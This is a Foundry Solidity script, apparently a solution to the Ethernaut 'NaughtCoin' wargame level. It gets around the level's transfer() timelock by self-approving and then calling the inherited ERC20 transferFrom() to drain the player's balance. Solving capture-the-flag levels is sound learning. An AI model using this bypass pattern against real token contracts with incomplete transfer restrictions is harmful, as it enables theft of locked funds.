// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console2} from "forge-std/Script.sol";
import {INaughtCoin} from "../src/interfaces/INaughtCoin.sol";

contract NaughtCoinScript is Script {
    function run() external {
        uint256 privateKey = vm.envUint("PRIVATE_KEY");
        address instance = vm.envAddress("INSTANCE_ADDRESS");
        address player = vm.addr(privateKey);

        // Any valid non-zero destination address other than player
        address recipient = address(0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266);

        INaughtCoin target = INaughtCoin(instance);

        uint256 balanceBefore = target.balanceOf(player);

        console2.log(" NaughtCoin Exploit ");
        console2.log("Target Instance:", instance);
        console2.log("Player Address :", player);
        console2.log("Balance Before :", balanceBefore);

        if (balanceBefore == 0) {
            console2.log("Player balance is already 0! Submit instance in Ethernaut.");
            return;
        }

        vm.startBroadcast(privateKey);

        // 1. Approve ourselves to spend our full token balance
        target.approve(player, balanceBefore);

        // 2. Call unguarded transferFrom() inherited from ERC20
        target.transferFrom(player, recipient, balanceBefore);

        vm.stopBroadcast();

        uint256 balanceAfter = target.balanceOf(player);
        console2.log("Balance After  :", balanceAfter);

        require(balanceAfter == 0, "Exploit failed: player still holds tokens");
        console2.log(">>> SUCCESS! All NaughtCoin transferred out! Submit instance in Ethernaut. <<<");
    }
}
